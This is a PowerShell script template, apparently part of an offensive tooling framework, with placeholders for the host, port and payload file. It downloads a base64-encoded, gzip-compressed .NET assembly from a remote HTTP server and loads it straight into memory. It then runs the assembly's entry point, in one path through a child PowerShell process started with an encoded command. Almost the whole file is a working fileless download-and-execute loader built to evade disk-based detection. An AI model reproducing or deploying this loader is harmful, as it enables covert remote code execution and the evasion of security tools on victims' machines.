function Invoke-InMemoryAssembly-{output_file} {
    [CmdletBinding()]
    param (
        [Parameter(Mandatory = $true)]
        [System.Reflection.Assembly]$Assembly,

        [Parameter(Mandatory = $false)]
        [string]$Arguments = ""
    )

    if (-not $Assembly.EntryPoint) {
        Write-Error "The provided binary does not have a Main entry point (it may be a DLL)."
        return
    }

    # 2. Safely split the argument string into an array (handles quotes and spaces perfectly)
    # [CommandLineParser]::SplitCommandLine('--arg "val with space"') -> @('--arg', 'val with space')
    $ArgArray = @()
    if (-not [string]::IsNullOrEmpty($Arguments)) {
        # Matches groups of non-space characters OR anything enclosed inside double quotes
        $Matches = [regex]::Matches($Arguments, '("[^"]*"|\S)+')
        foreach ($Match in $Matches) {
            # Trim off the wrapping outer quotes so the tool receives the literal string value
            $ArgArray += $Match.Value.Trim('"')
        }
    }
    # 3. Force PowerShell to wrap the string array as a single object parameter
    $WrappedArgs = , [string[]]$ArgArray

    # 4. Execute the tool
    try {
        $entryPoint = $Assembly.EntryPoint
        if ($null -eq $entryPoint) {
            $bindingFlags = [System.Reflection.BindingFlags] "NonPublic, Static, Public"
            $type = $assembly.GetTypes() | Where-Object { $_.Name -eq 'Program' }
            $entryPoint = $type.GetMethod("Main", $bindingFlags)
        }
        $entryPoint.Invoke($null, $WrappedArgs)
    }
    catch {
        Write-Error "Failed to execute assembly: $_"
    }
}

function Invoke-InMemoryDownload-{output_file} {
    [CmdletBinding()]
    param (
        [Parameter(Mandatory = $false)]
        [string]$Arguments = ""
    )

    Write-Output "Starting in-memory download and execution of {output_file}"
    $script = @"
`$data = (New-Object System.Net.WebClient).DownloadData('http://{http_ip}:{http_port}/{payload_file}');
`$base64String = [System.Text.Encoding]::UTF8.GetString(`$data);
`$decodedBytes = [Convert]::FromBase64String(`$base64String)
`$inputStream = New-Object System.IO.MemoryStream(, `$decodedBytes);
`$gzipStream = New-Object System.IO.Compression.GzipStream(`$inputStream, [System.IO.Compression.CompressionMode]::Decompress);
`$decompressedStream = New-Object System.IO.MemoryStream;
`$gzipStream.CopyTo(`$decompressedStream);
`$Assembly = [System.Reflection.Assembly]::Load(`$decompressedStream.ToArray());
`$Arguments = "$Arguments"
`$ArgArray = @()
if (-not [string]::IsNullOrEmpty(`$Arguments)) {
    # Matches groups of non-space characters OR anything enclosed inside double quotes
    `$Matches = [regex]::Matches(`$Arguments, '("[^"]*"|\S)+')
    foreach (`$Match in `$Matches) {
        # Trim off the wrapping outer quotes so the tool receives the literal string value
        `$ArgArray += `$Match.Value.Trim('"')
    }
}
Write-Output "Arguments parsed: `$ArgArray"
`$entryPoint = `$Assembly.EntryPoint
if (`$null -eq `$entryPoint) {
        Write-Output "Entry point is null, attempting to find Main method in Program class"
        `$bindingFlags = [System.Reflection.BindingFlags] "NonPublic, Static, Public"
        `$type = `$assembly.GetTypes() | Where-Object { $_.Name -eq 'Program' }
        `$entryPoint = `$type.GetMethod("Main", `$bindingFlags)        

}
`$WrappedArgs = , [string[]]`$ArgArray
`$entryPoint.Invoke(`$null, `$WrappedArgs)
"@

    if ($Global:Debug) {
        Write-Output "Script is $script"
    }
    $encodedScript = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($script))
    if ($Global:Debug) {
        Write-Output "Encoded script is $encodedScript"
    }
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = "powershell.exe"
    $psi.Arguments = "-EncodedCommand $encodedScript"
    $psi.RedirectStandardOutput = $false
    $psi.RedirectStandardError = $false
    $psi.UseShellExecute = $false
    $process = New-Object System.Diagnostics.Process
    $process.StartInfo = $psi
    try {        
        $process.Start() | Out-Null
        while (-not $process.HasExited) {
            Start-Sleep -Milliseconds 100
        }
    }
    catch {
        Write-Error "An error occurred while waiting for the process to exit: $_"
    }
    finally {
        if ($process -and -not $process.HasExited) {
            Write-Host "Process is still running and will be killed."
            $process.Kill()
            Write-Host "Process has been killed."
        }
    }
}

function Invoke-InMemory-{output_file} {
    param (
        [Parameter(Mandatory = $false)]
        [string]$Arguments = ""
    )
    if ($Global:UseDownload) {
        Write-Output "Using download method for {output_file}"
        Invoke-InMemoryDownload-{output_file} -Arguments $Arguments
    }
    else {
        Write-Output "Using in-memory assembly method for {output_file}"
        Invoke-InMemoryAssembly-{output_file} -Assembly $Global:Assembly -Arguments $Arguments
    }
}

function Initialize-Assembly-{output_file} {
    $Global:UseDownload = $false
    $data = (New-Object System.Net.WebClient).DownloadData('http://{http_ip}:{http_port}/{payload_file}');
    $Global:Base64String = [System.Text.Encoding]::UTF8.GetString($data);
    $decodedBytes = [Convert]::FromBase64String($Global:Base64String)
    $inputStream = New-Object System.IO.MemoryStream(, $decodedBytes);
    $gzipStream = New-Object System.IO.Compression.GzipStream($inputStream, [System.IO.Compression.CompressionMode]::Decompress);
    $decompressedStream = New-Object System.IO.MemoryStream;
    $gzipStream.CopyTo($decompressedStream);
    $Assembly = [System.Reflection.Assembly]::Load($decompressedStream.ToArray());
    $Global:Assembly = $Assembly;
}

$Global:UseDownload = $true
